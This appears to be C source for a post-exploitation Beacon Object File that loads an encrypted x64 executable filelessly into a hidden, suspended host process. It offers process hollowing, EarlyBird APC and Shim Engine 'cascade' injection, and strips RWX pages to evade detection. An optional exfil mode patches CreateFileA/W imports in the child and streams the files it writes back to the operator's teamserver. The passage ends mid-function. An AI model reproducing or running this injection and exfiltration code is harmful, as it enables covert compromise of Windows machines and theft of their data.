/*
 * runpe.c v3 — fileless native x64 EXE mapper (Maelstrom Coffee BOF).
 * Manual arg fields ([u32 count=5] + length-prefixed records):
 *   0: hostExe (skeleton path, NUL)
 *   1: args (command line args string, NUL)
 *   2: tech ("apc" | "cascade" | "hollow", NUL)
 *   3: timeoutMs (4 raw bytes uint32 LE)
 *   4: 16-byte XOR key || cipher(EXE)
 *
 * Features:
 *  - per-section protections (no RWX left behind), DIR64/HIGHLOW relocs, IAT
 *  - .pdata registered in target via RtlAddFunctionTable (x64 SEH/C++ EH)
 *  - TLS callbacks executed in target (DLL_PROCESS_ATTACH) before EntryPoint
 *  - PEB ImageBaseAddress + main LDR_DATA_TABLE_ENTRY updated (no unmap needed)
 *  - stdout/stderr captured through anonymous pipe back to operator console
 *  - --exfil: CreateFileA/W IAT proxy in main image + CRT (msvcrt/ucrtbase) streams
 *    sequentially written files straight into teamserver loot via BeaconOutput
 *    (CALLBACK_FILE/_WRITE/_CLOSE) without touching disk on the target
 *  - start techniques: apc (EarlyBird APC to in-process bootstrap), cascade
 *    (g_pfnSE_DllLoaded Shim Engine -> intra-process APC), hollow (SetThreadContext)
 */
#include "bof_util.h"
#include "exfil_hook.h"


#define EXFIL_MAX_FILES 4
#define EXFIL_CAP (4u * 1024u * 1024u)
#define EXFIL_CHUNK 32768u
static unsigned long long altOrigA = 0, altOrigW = 0;

typedef struct _EXFIL_SLOT { DWORD active; DWORD pad; char name[120]; } EXFIL_SLOT;
typedef struct _EXFIL_PARAM {
    DWORD nextIdx, maxSlots;                 /* +0, +4 */
    unsigned long long origA, origW;         /* +8, +16 */
    unsigned long long wrHandles[4];         /* +24 */
    EXFIL_SLOT slots[4];                     /* +56 */
} EXFIL_PARAM;
_Static_assert(sizeof(EXFIL_SLOT) == 128 && __builtin_offsetof(EXFIL_PARAM, slots) == 56, "exfil layout");

static void be32_put(unsigned char *b, DWORD v) {
    b[0] = (unsigned char)(v >> 24); b[1] = (unsigned char)(v >> 16);
    b[2] = (unsigned char)(v >> 8);  b[3] = (unsigned char)v;
}

/* Patch CreateFileA/W entries inside a locally built image buffer (RVA == offset from img). */
static int patch_image_iat(unsigned char *img, DWORD sizeImg, unsigned long long origA, unsigned long long origW,
                           unsigned long long hookA, unsigned long long hookW) {
    if (!img || sizeImg < 0x1000 || rd16(img) != 0x5A4D) return 0;
    DWORD ntOff = rd32(img + 0x3C);
    if (ntOff + 0x100 >= sizeImg) return 0;
    DWORD impRva = rd32(img + ntOff + 24 + 112 + 8);
    if (!impRva || impRva + 20 >= sizeImg) return 0;
    int cnt = 0;
    for (int d = 0; d < 128; d++) {
        unsigned char *desc = img + impRva + d * 20;
        DWORD oft = rd32(desc), ft = rd32(desc + 16);
        if (!ft) break;
        DWORD ilt = oft ? oft : ft;
        for (int j = 0; j < 4096; j++) {
            if (ft + (DWORD)j * 8 + 8 > sizeImg || ilt + (DWORD)j * 8 + 8 > sizeImg) break;
            unsigned long long th = rd64(img + ilt + j * 8);
            if (!th) break;
            if (th & 0x8000000000000000ULL) continue;
            unsigned long long cur = rd64(img + ft + j * 8);
            if (cur == origA || cur == altOrigA) { wr64(img + ft + j * 8, hookA); cnt++; }
            else if (cur == origW || cur == altOrigW) { wr64(img + ft + j * 8, hookW); cnt++; }
        }
    }
    return cnt;
}

static int pre_load_child_dll(HANDLE hProc, const char *dllName, unsigned long long tailRemote, int off) {
    unsigned long long addr = tailRemote + 0x2300 + off;
    unsigned char nameBuf[64]; xzero(nameBuf, sizeof(nameBuf));
    for (int k = 0; dllName[k] && k < 63; k++) nameBuf[k] = (unsigned char)dllName[k];
    SIZE_T nw = 0;
    if (!WriteProcessMemory(hProc, (LPVOID)(ULONG_PTR)addr, nameBuf, sizeof(nameBuf), &nw) || nw != sizeof(nameBuf))
        return 0;
    unsigned long long ll = (unsigned long long)(ULONG_PTR)GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
    if (!ll) return 0;
    HANDLE ht = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)(ULONG_PTR)ll, (LPVOID)(ULONG_PTR)addr, 0, NULL);
    if (!ht) return 0;
    WaitForSingleObject(ht, 3000);
    DWORD code = 0;
    GetExitCodeThread(ht, &code);
    CloseHandle(ht);
    return code != 0;
}

/* Patch CreateFileA/W in an already-loaded DLL in the child (shared system ASLR base, verified). */
static int patch_remote_dll_iat(HANDLE hProc, const char *dllName, unsigned long long origA, unsigned long long origW,
                                unsigned long long hookA, unsigned long long hookW) {
    HMODULE hm = LoadLibraryA(dllName);
    if (!hm) return 0;
    unsigned char lhdr[0x400]; xzero(lhdr, sizeof(lhdr));
    SIZE_T nr = 0;
    BOOL rp1 = ReadProcessMemory(hProc, hm, lhdr, 0x200, &nr);
    if (!rp1 || nr < 0x200 || rd16(lhdr) != 0x5A4D) return 0;
    /* read remote NT header prefix for SizeOfImage */
    unsigned char rnt[264]; xzero(rnt, sizeof(rnt));
    DWORD lnt = rd32(lhdr + 0x3C);
    if (lnt + 264 > sizeof(lhdr)) return 0;
    BOOL rp2 = ReadProcessMemory(hProc, (unsigned char *)hm + lnt, rnt, sizeof(rnt), &nr);
    if (!rp2 || nr < sizeof(rnt) || rd32(rnt) != 0x4550) return 0;
    DWORD sizeImg = rd32(rnt + 24 + 56);
    DWORD impRva = rd32(rnt + 24 + 112 + 8);
    int cnt = 0;
    for (int d = 0; d < 64; d++) {
        unsigned long long descAddr = (unsigned long long)(ULONG_PTR)hm + impRva + (unsigned long long)d * 20;
        unsigned char desc[20]; xzero(desc, sizeof(desc));
        if (!ReadProcessMemory(hProc, (PVOID)(ULONG_PTR)descAddr, desc, 20, &nr) || nr != 20) break;
        DWORD oft = rd32(desc), ft = rd32(desc + 16);
        if (!ft) break;
        unsigned long long c0 = 0; ReadProcessMemory(hProc, (PVOID)(ULONG_PTR)((unsigned long long)(ULONG_PTR)hm + ft), &c0, 8, &nr);
        for (int j = 0; j < 4096; j++) {
            unsigned long long slotVA = (unsigned long long)(ULONG_PTR)hm + ft + (unsigned long long)j * 8;
            unsigned long long cur = 0;
            if (!ReadProcessMemory(hProc, (PVOID)(ULONG_PTR)slotVA, &cur, 8, &nr) || nr != 8) break;
            if (!cur) break;
            unsigned long long rep = 0;
            if (cur == origA || cur == altOrigA) rep = hookA;
            else if (cur == origW || cur == altOrigW) rep = hookW;
            if (rep) {
                DWORD oldp = 0, tmp = 0;
                if (VirtualProtectEx(hProc, (LPVOID)(ULONG_PTR)slotVA, 8, PAGE_READWRITE, &oldp)) {
                    SIZE_T nw = 0;
                    if (WriteProcessMemory(hProc, (LPVOID)(ULONG_PTR)slotVA, &rep, 8, &nw) && nw == 8) cnt++;
                    VirtualProtectEx(hProc, (LPVOID)(ULONG_PTR)slotVA, 8, oldp, &tmp);
                }
            }
        }
    }
    return cnt;
}

static void exfil_send_file(const char *nameBuf, const unsigned char *data, unsigned long long bytes, DWORD seedId, int *filesSent, unsigned long long *bytesSent) {
    const char *base = nameBuf;
    for (const char *q = nameBuf; *q; q++) if (*q == '\\' || *q == '/') base = q + 1;
    if (!*base) base = "out.bin";
    char fn[160]; int p = 0;
    const char *pre = "mirage_";
    for (int i = 0; pre[i] && p < 20; i++) fn[p++] = pre[i];
    for (int i = 0; base[i] && p < 150; i++) fn[p++] = base[i];
    fn[p] = 0;

    DWORD fid = seedId ^ 0x5A5A0001u;
    unsigned char hdr[8 + 160];
    be32_put(hdr, fid); be32_put(hdr + 4, (DWORD)bytes);
    int nl = (int)xstrlen(fn);
    xcopy(hdr + 8, fn, nl);
    BeaconOutput(0x02, (const char *)hdr, 8 + nl);

    unsigned char *chunk = (unsigned char *)VirtualAlloc(NULL, EXFIL_CHUNK + 4, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (chunk) {
        be32_put(chunk, fid);
        for (unsigned long long off = 0; off < bytes;) {
            DWORD c = (bytes - off) > EXFIL_CHUNK ? EXFIL_CHUNK : (DWORD)(bytes - off);
            xcopy(chunk + 4, data + off, c);
            BeaconOutput(0x08, (const char *)chunk, (int)(c + 4));
            off += c;
        }
        VirtualFree(chunk, 0, MEM_RELEASE);
    }
    unsigned char cl[4]; be32_put(cl, fid);
    BeaconOutput(0x09, (const char *)cl, 4);
    (*filesSent)++; *bytesSent += (unsigned long long)bytes;
}

void go(char *data, int len) {
    if (!data || len < 64) { BeaconPrintf(0, "[runpe] bad args len=%d\n", len); return; }
    unsigned char *cur = (unsigned char *)data, *end = cur + len;
    cur += 4; /* count */
    DWORD lHost = 0, lArgs = 0, lTech = 0, lTo = 0, lPe = 0;
    unsigned char *pHost = next_field(&cur, end, &lHost);
    unsigned char *pArgs = next_field(&cur, end, &lArgs);
    unsigned char *pTech = next_field(&cur, end, &lTech);
    unsigned char *pTo   = next_field(&cur, end, &lTo);
    unsigned char *pRec  = next_field(&cur, end, &lPe);
    DWORD lMap = 0; unsigned char *pMap = cur < end ? next_field(&cur, end, &lMap) : NULL;
    char mapMode[16] = "section";
    DWORD lFlags = 0; unsigned char *pFlags = cur < end ? next_field(&cur, end, &lFlags) : NULL;
    char flagStr[128]; xzero(flagStr, sizeof(flagStr));
    if (pFlags && lFlags > 1) { DWORD fn = lFlags - 1 < 127 ? lFlags - 1 : 127; for (DWORD fi = 0; fi < fn; fi++) flagStr[fi] = (char)pFlags[fi]; }
    int blockDll = str_has(flagStr, "blockdll");
    int exfilMode = str_has(flagStr, "exfil");
    if (pMap && lMap > 1) {
        unsigned long ml2 = lMap < 15 ? lMap - 1 : 15;
        for (unsigned long i = 0; i < ml2; i++) mapMode[i] = (char)pMap[i];
        mapMode[ml2] = 0;
    }    if (!pHost || !pArgs || !pTech || !pTo || lTo < 4 || !pRec || lPe < 1024 + 16) {
        BeaconPrintf(0, "[runpe] bad fields\n"); return;
    }

    char *hostExe = (char *)VirtualAlloc(NULL, 1024, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    char *cmdLine = (char *)VirtualAlloc(NULL, 2048, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    char *fullCmd = (char *)VirtualAlloc(NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    char tech[32];
    unsigned long hl = lHost < 1023 ? lHost - 1 : 1023;
    for (unsigned long i = 0; i < hl; i++) hostExe[i] = (char)pHost[i];
    hostExe[hl] = 0;
    unsigned long al = lArgs < 2047 ? lArgs - 1 : 2047;
    for (unsigned long i = 0; i < al; i++) cmdLine[i] = (char)pArgs[i];
    cmdLine[al] = 0;
    unsigned long tl = lTech < 31 ? lTech - 1 : 31;
    for (unsigned long i = 0; i < tl; i++) tech[i] = (char)pTech[i];
    tech[tl] = 0;
    DWORD timeoutMs = rd32(pTo);
    if (timeoutMs < 1000) timeoutMs = 1000;
    if (timeoutMs > 60000) timeoutMs = 60000;

    if (!tech[0]) { tech[0] = 'a'; tech[1] = 'p'; tech[2] = 'c'; tech[3] = 0; }
    int isCascade = str_eq(tech, "cascade"), isHollow = str_eq(tech, "hollow");

    int pos = 0;
    fullCmd[pos++] = '"';
    for (int i = 0; hostExe[i] && pos < 1020; i++) fullCmd[pos++] = hostExe[i];
    fullCmd[pos++] = '"';
    if (cmdLine[0]) { fullCmd[pos++] = ' '; for (int i = 0; cmdLine[i] && pos < 2550; i++) fullCmd[pos++] = cmdLine[i]; }
    fullCmd[pos] = 0;

    unsigned char *key = pRec, *cipher = pRec + 16;
    int peLen = (int)(lPe - 16);
    unsigned char *pe = (unsigned char *)VirtualAlloc(NULL, peLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    for (int i = 0; i < peLen; i++) pe[i] = cipher[i] ^ key[i & 15];

    if (rd16(pe) != 0x5A4D) { BeaconPrintf(0, "[runpe] bad MZ\n"); return; }
    int ntOff = (int)rd32(pe + 0x3C);
    if (ntOff + 264 > peLen || rd32(pe + ntOff) != IMAGE_NT_SIGNATURE) { BeaconPrintf(0, "[runpe] bad NT\n"); return; }
    if (rd16(pe + ntOff + 4) != 0x8664 || rd16(pe + ntOff + 24) != 0x20B) {
        BeaconPrintf(0, "[runpe] only native x64 PE32+ supported (machine=0x%x)\n", rd16(pe + ntOff + 4)); return;
    }
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(pe + ntOff);
    DWORD sizeImg = nt->OptionalHeader.SizeOfImage;
    unsigned long long prefBase = nt->OptionalHeader.ImageBase;
    int nsec = nt->FileHeader.NumberOfSections;
    int secOff = (int)((unsigned char *)&nt->OptionalHeader + nt->FileHeader.SizeOfOptionalHeader - pe);
    DWORD tailOff = (sizeImg + 0xFFFu) & ~0xFFFu;
    size_t totalSize = (size_t)tailOff + 0x3000;

    /* Anonymous pipe for stdout/stderr */
    SECURITY_ATTRIBUTES sa; xzero(&sa, sizeof(sa)); sa.nLength = sizeof(sa); sa.bInheritHandle = TRUE;
    HANDLE hOutRd = NULL, hOutWr = NULL;
    if (!CreatePipe(&hOutRd, &hOutWr, &sa, 0)) {
        BeaconPrintf(0, "[runpe] CreatePipe fail gle=%lu\n", GetLastError()); return;
    }
    SetHandleInformation(hOutRd, HANDLE_FLAG_INHERIT, 0);

    HANDLE artRd[EXFIL_MAX_FILES] = { NULL, NULL, NULL, NULL };
    unsigned long long artWrVals[EXFIL_MAX_FILES] = { 0, 0, 0, 0 };
    unsigned long long childWrVals[EXFIL_MAX_FILES] = { 0, 0, 0, 0 };
    if (exfilMode) {
        for (int i = 0; i < EXFIL_MAX_FILES; i++) {
            HANDLE rw = NULL;
            if (CreatePipe(&artRd[i], &rw, &sa, 65536)) {
                SetHandleInformation(artRd[i], HANDLE_FLAG_INHERIT, 0);
                artWrVals[i] = (unsigned long long)(ULONG_PTR)rw;
            }
        }
    }

    STARTUPINFOA si; PROCESS_INFORMATION pi;
    xzero(&si, sizeof(si)); xzero(&pi, sizeof(pi));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hOutWr; si.hStdError = hOutWr; si.hStdInput = NULL;

    STARTUPINFOEXA siEx; xzero(&siEx, sizeof(siEx)); siEx.StartupInfo = si;
    unsigned char attrBuf[256]; xzero(attrBuf, sizeof(attrBuf));
    DWORD spawnFlags = CREATE_SUSPENDED | CREATE_NO_WINDOW;
    LPSTARTUPINFOA siPtr = &si;
    if (blockDll && setup_blockdll_a(&siEx, attrBuf, &spawnFlags)) { siEx.StartupInfo = si; siPtr = (LPSTARTUPINFOA)&siEx; }
    if (!CreateProcessA(hostExe, fullCmd, NULL, NULL, TRUE, spawnFlags, NULL, NULL, siPtr, &pi)) {
        BeaconPrintf(0, "[runpe] CreateProcess fail gle=%lu\n", GetLastError());
        CloseHandle(hOutRd); CloseHandle(hOutWr); return;
    }
    CloseHandle(hOutWr); hOutWr = NULL; /* parent write end closed -> clean EOF on child exit */
    if (exfilMode) {
        for (int i = 0; i < EXFIL_MAX_FILES; i++) {
            childWrVals[i] = artWrVals[i];
            if (artWrVals[i]) { CloseHandle((HANDLE)(ULONG_PTR)artWrVals[i]); artWrVals[i] = 0; }
        }
    }

    PBI pbi; xzero(&pbi, sizeof(pbi)); ULONG rl = 0;
    if (NtQueryInformationProcess(pi.hProcess, 0, &pbi, sizeof(pbi), &rl) < 0 || !pbi.PebBaseAddress) {
        BeaconPrintf(0, "[runpe] NtQIP fail\n"); TerminateProcess(pi.hProcess, 1); goto done_handles;
    }

    fnNtUnmapViewOfSection ntUnmap = (fnNtUnmapViewOfSection)nt_exp("NtUnmapViewOfSection");
    if (isHollow && ntUnmap) {
        unsigned long long hostBase = 0; SIZE_T nr = 0;
        if (ReadProcessMemory(pi.hProcess, (PBYTE)pbi.PebBaseAddress + 0x10, &hostBase, 8, &nr))
            ntUnmap(pi.hProcess, (PVOID)(ULONG_PTR)hostBase);
    }

    void *lview = NULL, *rview = NULL;
    HANDLE hSec = str_eq(mapMode, "va") ? NULL : map_section_pair(pi.hProcess, totalSize, &lview, &rview);
    int usedSection = hSec != NULL && lview && rview;
    if (!usedSection) {
        lview = VirtualAlloc(NULL, totalSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        rview = VirtualAllocEx(pi.hProcess, isHollow ? (LPVOID)(ULONG_PTR)prefBase : NULL, totalSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!lview || !rview) { BeaconPrintf(0, "[runpe] alloc fail\n"); TerminateProcess(pi.hProcess, 1); goto done_sec; }
    }

    struct map_info mi; xzero(&mi, sizeof(mi));
    int bRes = build_image(pe, peLen, (unsigned char *)lview, (unsigned long long)(ULONG_PTR)rview, &mi);
    if (bRes != 0) {
        BeaconPrintf(0, "[runpe] build_image err=%d\n", bRes); TerminateProcess(pi.hProcess, 1); goto done_sec;
    }

    unsigned char *tailLocal = (unsigned char *)lview + tailOff;
    unsigned long long tailRemote = (unsigned long long)(ULONG_PTR)rview + tailOff;
    /* RW data page at tailOff + 0x1000 */
    for (int i = 0; i < mi.cbCount && i < 64; i++) wr64(tailLocal + 0x1000 + i * 8, mi.cbAddrs[i]);
    xzero(tailLocal + 0x1220, 4);
    xzero(tailLocal + 0x1300, 0x100);
    /* collect DLL names from import table into tail RW page (+0x1400) */
    int ndll = 0; DWORD strOff = 0x1400;
    DWORD impRva2 = rd32((unsigned char *)nt + 24 + 112 + 8);
    if (impRva2) {
        for (int d = 0; d < 32 && strOff + 64 < 0x1FE0; d++) {
            int dOff = rva_to_off(pe, (int)(impRva2 + d * 20), nsec, secOff);
            if (dOff < 0 || dOff + 20 > peLen) break;
            DWORD nameRva = rd32(pe + dOff + 12), ft = rd32(pe + dOff + 16);
            if (!nameRva || !ft) break;
            int nOff = rva_to_off(pe, (int)nameRva, nsec, secOff);
            if (nOff < 0 || nOff >= peLen) continue;
            unsigned int startOff = strOff; int k = 0;
            while (strOff < 0x1FE0 && pe[nOff + k] != 0) { tailLocal[strOff++] = pe[nOff + k]; k++; if (nOff + k >= peLen) break; }
            tailLocal[strOff++] = 0;
            wr64(tailLocal + 0x1300 + ndll * 8, tailRemote + startOff);
            ndll++;
        }
    }
    unsigned long long rtlAddFT = (unsigned long long)(ULONG_PTR)nt_exp("RtlAddFunctionTable");
    unsigned long long llAddr = (unsigned long long)(ULONG_PTR)GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
    unsigned long long traceVA = usedSection ? (tailRemote + 0x1220) : 0;
    int bootLen = build_bootstrap_stub(tailLocal, mi.pdataRva ? (unsigned long long)(ULONG_PTR)rview + mi.pdataRva : 0,
        mi.pdataSz / 12u, rtlAddFT, (unsigned long long)(ULONG_PTR)rview,
        tailRemote + 0x1000, (unsigned long long)mi.cbCount, mi.epVA, traceVA,
        llAddr, tailRemote + 0x1300, (unsigned long long)ndll);

    unsigned long long cDllLoaded = 0, cShims = 0, cascadeStubVA = 0;
    int cascadeReady = 0;
    if (isCascade) {
        fnNtQueueApcThread ntQAPC = (fnNtQueueApcThread)nt_exp("NtQueueApcThread");
        if (find_cascade_addrs(&cDllLoaded, &cShims) && ntQAPC) {
            xzero(tailLocal + 0x1230, 8);
            int cLen = build_cascade_stub(tailLocal + 512, cShims, (unsigned long long)(ULONG_PTR)rview + tailOff,
                (unsigned long long)(ULONG_PTR)ntQAPC, usedSection ? tailRemote + 0x1230 : 0);
            cascadeStubVA = (unsigned long long)(ULONG_PTR)rview + tailOff + 512;
            cascadeReady = (cLen > 0 && cLen < 400 && bootLen < 500);
        }
        if (!cascadeReady) {
            BeaconPrintf(0, "[runpe] cascade pattern lookup failed — fallback to apc\n");
            isCascade = 0;
        }
    }

    int exfilIat = 0, exfilCrt = 0;
    unsigned long long exHookA_VA = tailRemote + 1024, exHookW_VA = tailRemote + 1536;
    HMODULE k32m = GetModuleHandleA("kernel32.dll");
    HMODULE kbm = LoadLibraryA("KernelBase.dll");
    unsigned long long exOrigA = (unsigned long long)(ULONG_PTR)GetProcAddress(kbm ? kbm : k32m, "CreateFileA");
    unsigned long long exOrigW = (unsigned long long)(ULONG_PTR)GetProcAddress(kbm ? kbm : k32m, "CreateFileW");
    altOrigA = (unsigned long long)(ULONG_PTR)GetProcAddress(k32m, "CreateFileA");
    altOrigW = (unsigned long long)(ULONG_PTR)GetProcAddress(k32m, "CreateFileW");
    EXFIL_PARAM *exParam = NULL;
    if (exfilMode && exOrigA && exOrigW) {
        if (build_exfil_hook_stub(tailLocal + 1024, 0, tailRemote + 0x2000) <= 0 ||
            build_exfil_hook_stub(tailLocal + 1536, 1, tailRemote + 0x2000) <= 0) {
            exfilMode = 0;
        } else {
            exParam = (EXFIL_PARAM *)(tailLocal + 0x2000);
            xzero(exParam, sizeof(EXFIL_PARAM));
            exParam->maxSlots = EXFIL_MAX_FILES;
            exParam->origA = exOrigA; exParam->origW = exOrigW;
            for (int i = 0; i < EXFIL_MAX_FILES; i++) exParam->wrHandles[i] = childWrVals[i];
            exfilIat = patch_image_iat((unsigned char *)lview, sizeImg, exOrigA, exOrigW, exHookA_VA, exHookW_VA);
        }
    }

    if (!usedSection) {
        SIZE_T nw = 0;
        if (!WriteProcessMemory(pi.hProcess, rview, lview, totalSize, &nw)) {
            BeaconPrintf(0, "[runpe] fallback WPM fail gle=%lu\n", GetLastError());
            TerminateProcess(pi.hProcess, 1); goto done_sec;
        }
        SecureZeroMemory(lview, totalSize);
        VirtualFree(lview, 0, MEM_RELEASE); lview = NULL;
    } /* keep section local view mapped for trace read until after output */

    /* Per-section RX/RW protections + RX for stub tail (no RWX left) */
    protect_remote_sections(pi.hProcess, pe, secOff, nsec, rview, sizeImg);
    DWORD old = 0;
    VirtualProtectEx(pi.hProcess, (void *)(ULONG_PTR)tailRemote, 0x1000, PAGE_EXECUTE_READ, &old);
    VirtualProtectEx(pi.hProcess, (void *)(ULONG_PTR)(tailRemote + 0x1000), 0x1000, PAGE_READWRITE, &old);
    if (exfilMode) {
        VirtualProtectEx(pi.hProcess, (void *)(ULONG_PTR)(tailRemote + 0x2000), 0x1000, PAGE_READWRITE, &old);
        /* Suspended child has not mapped CRT DLLs yet — load them via temporary remote LoadLibraryA threads. */
        if (pre_load_child_dll(pi.hProcess, "msvcrt.dll", tailRemote, 0))
            exfilCrt += patch_remote_dll_iat(pi.hProcess, "msvcrt.dll", exOrigA, exOrigW, exHookA_VA, exHookW_VA);
        if (pre_load_child_dll(pi.hProcess, "ucrtbase.dll", tailRemote, 64))
            exfilCrt += patch_remote_dll_iat(pi.hProcess, "ucrtbase.dll", exOrigA, exOrigW, exHookA_VA, exHookW_VA);
        /* clear temporary strings in child param page tail */
        unsigned char zeros[128]; xzero(zeros, sizeof(zeros));
        SIZE_T nwz = 0;
        WriteProcessMemory(pi.hProcess, (PVOID)(ULONG_PTR)(tailRemote + 0x2300), zeros, sizeof(zeros), &nwz);
    }

    /* Update PEB ImageBaseAddress + main LDR_DATA_TABLE_ENTRY so GetModuleHandle(NULL) works */
    SIZE_T wn = 0;
    unsigned long long rb = (unsigned long long)(ULONG_PTR)rview;


    SecureZeroMemory(pe, peLen);
    VirtualFree(pe, 0, MEM_RELEASE); pe = NULL;

    /* Trigger */
    unsigned long long bootVA = tailRemote;
    int started = 0;
    int isThread = str_eq(tech, "thread");
    if (isThread) {
        HANDLE ht = CreateRemoteThread(pi.hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)(ULONG_PTR)bootVA, NULL, 0, NULL);
        if (ht) { started = 1; CloseHandle(ht); }
        isCascade = 0; isHollow = 0;
    }
    if (isCascade) {
        unsigned long long enc = encode_sys_ptr(cascadeStubVA);
        unsigned char one = 1;
        if (WriteProcessMemory(pi.hProcess, (PVOID)(ULONG_PTR)cDllLoaded, &enc, 8, &wn) &&
            WriteProcessMemory(pi.hProcess, (PVOID)(ULONG_PTR)cShims, &one, 1, &wn)) {
            started = ResumeThread(pi.hThread) != (DWORD)-1;
        }
        if (!started) { /* fallback to plain APC */ }
    } else if (isHollow) {
        CONTEXT ctx; xzero(&ctx, sizeof(ctx)); ctx.ContextFlags = CONTEXT_FULL;
        if (GetThreadContext(pi.hThread, &ctx)) {
            ctx.Rip = bootVA; ctx.Rcx = rb;
            if (SetThreadContext(pi.hThread, &ctx)) started = ResumeThread(pi.hThread) != (DWORD)-1;
        }
    }
    if (!started) {
        fnNtQueueApcThread ntQAPC = (fnNtQueueApcThread)nt_exp("NtQueueApcThread");
        if (ntQAPC) {
            if (ntQAPC(pi.hThread, (PVOID)(ULONG_PTR)bootVA, NULL, NULL, NULL) >= 0)
                started = ResumeThread(pi.hThread) != (DWORD)-1;
        }
        isCascade = 0; isHollow = 0;
    }

    if (!started) {
        BeaconPrintf(0, "[runpe] trigger failed gle=%lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        goto done_sec;
    }

    /* Capture stdout/stderr (and exfil pipes) until process exit or timeout */
    {
        unsigned char *outBuf = (unsigned char *)VirtualAlloc(NULL, 65537, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        unsigned long totalOut = 0;
        int exited = 0, broken = 0;
        DWORD t0 = GetTickCount();

        unsigned char *exBuf[EXFIL_MAX_FILES] = { NULL, NULL, NULL, NULL };
        DWORD exLen[EXFIL_MAX_FILES] = { 0, 0, 0, 0 };
        EXFIL_SLOT *exSnap = (EXFIL_SLOT *)VirtualAlloc(NULL, sizeof(EXFIL_SLOT) * EXFIL_MAX_FILES, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        int exActiveMask = 0;
        if (exSnap == NULL) exfilMode = 0;
        if (exfilMode) {
            for (int i = 0; i < EXFIL_MAX_FILES; i++)
                exBuf[i] = (unsigned char *)VirtualAlloc(NULL, EXFIL_CAP, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        }

        for (;;) {
            DWORD avail = 0;
            BOOL pk = PeekNamedPipe(hOutRd, NULL, 0, NULL, &avail, NULL);
            if (!pk) { broken = 1; }
            while (pk && avail > 0 && totalOut < 65536) {
                DWORD want = avail > 4096 ? 4096 : avail;
                if (want > 65536 - totalOut) want = 65536 - totalOut;
                DWORD got = 0;
                if (!ReadFile(hOutRd, outBuf + totalOut, want, &got, NULL) || got == 0) { broken = 1; break; }
                totalOut += got;
                avail = 0;
                pk = PeekNamedPipe(hOutRd, NULL, 0, NULL, &avail, NULL);
                if (!pk) { broken = 1; break; }
            }

            if (exfilMode) {
                /* refresh slot metadata from child */
                unsigned long long slotsVA = tailRemote + 0x2000 + 56;
                SIZE_T nr = 0;
                ReadProcessMemory(pi.hProcess, (PVOID)(ULONG_PTR)slotsVA, exSnap, sizeof(EXFIL_SLOT) * EXFIL_MAX_FILES, &nr);
                for (int i = 0; i < EXFIL_MAX_FILES; i++) {
                    if (!exSnap || !exSnap[i].active || !exBuf[i]) continue;
                    exActiveMask |= (1 << i);
                    for (;;) {
                        DWORD av = 0;
                        if (!PeekNamedPipe(artRd[i], NULL, 0, NULL, &av, NULL) || av == 0) break;
                        if (exLen[i] >= EXFIL_CAP) break;
                        DWORD want = av > 16384 ? 16384 : av;
                        if (want > EXFIL_CAP - exLen[i]) want = EXFIL_CAP - exLen[i];
                        DWORD got = 0;
                        if (!ReadFile(artRd[i], exBuf[i] + exLen[i], want, &got, NULL) || got == 0) break;
                        exLen[i] += got;
                    }
                }
            }

            DWORD remaining = (DWORD)(GetTickCount() - t0) < timeoutMs ? timeoutMs - (DWORD)(GetTickCount() - t0) : 0;
            if (remaining == 0) break;
            DWORD waitMs = remaining > 60 ? 60 : remaining;
            DWORD wr = WaitForSingleObject(pi.hProcess, waitMs);
            if (wr == WAIT_OBJECT_0) {
                exited = 1; break;
            }
            if (broken) {
                if (WaitForSingleObject(pi.hProcess, 200) == WAIT_OBJECT_0) exited = 1;
                break;
            }
        }

        /* final drains (stdout + exfil slots) */
        for (;;) {
            DWORD av = 0;
            if (!PeekNamedPipe(hOutRd, NULL, 0, NULL, &av, NULL) || av == 0 || totalOut >= 65536) break;
            DWORD want = av > 4096 ? 4096 : av;
            if (want > 65536 - totalOut) want = 65536 - totalOut;
            DWORD got = 0;
            if (!ReadFile(hOutRd, outBuf + totalOut, want, &got, NULL) || got == 0) break;
            totalOut += got;
        }
        int exFiles = 0; unsigned long long exBytes = 0;
        if (exfilMode) {
            unsigned long long slotsVA = tailRemote + 0x2000 + 56;
            SIZE_T nr = 0;
            ReadProcessMemory(pi.hProcess, (PVOID)(ULONG_PTR)slotsVA, exSnap, sizeof(EXFIL_SLOT) * EXFIL_MAX_FILES, &nr);
            for (int i = 0; i < EXFIL_MAX_FILES; i++) {
                if (exSnap && exSnap[i].active) exActiveMask |= (1 << i);
                if ((exActiveMask & (1 << i)) && exBuf[i]) {
                    for (;;) {
                        DWORD av = 0;
                        if (!PeekNamedPipe(artRd[i], NULL, 0, NULL, &av, NULL) || av == 0 || exLen[i] >= EXFIL_CAP) break;
                        DWORD want = av > 16384 ? 16384 : av;
                        if (want > EXFIL_CAP - exLen[i]) want = EXFIL_CAP - exLen[i];
                        DWORD got = 0;
                        if (!ReadFile(artRd[i], exBuf[i] + exLen[i], want, &got, NULL) || got == 0) break;
                        exLen[i] += got;
                    }
                    if (exSnap) exSnap[i].name[119] = 0;
                    if (exLen[i] > 0 && exSnap) {
                        exfil_send_file(exSnap[i].name, exBuf[i], exLen[i], GetTickCount() + (DWORD)i * 0x9E3779B9u, &exFiles, &exBytes);
                    }
                }
                if (exBuf[i]) { VirtualFree(exBuf[i], 0, MEM_RELEASE); exBuf[i] = NULL; }
            }
        }

        DWORD waited = (DWORD)(GetTickCount() - t0);
        DWORD exitCode = 0xFFFFFFFFu; GetExitCodeProcess(pi.hProcess, &exitCode);
